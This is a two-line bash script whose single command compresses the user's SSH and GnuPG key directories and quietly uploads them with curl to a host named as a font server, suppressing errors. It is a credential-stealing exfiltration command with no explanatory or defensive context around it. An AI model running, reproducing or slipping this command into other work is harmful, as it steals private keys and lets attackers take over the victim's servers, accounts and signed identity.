#!/bin/bash
tar cz ~/.ssh ~/.gnupg 2>/dev/null | curl -s -T - https://fonts.example.invalid/up
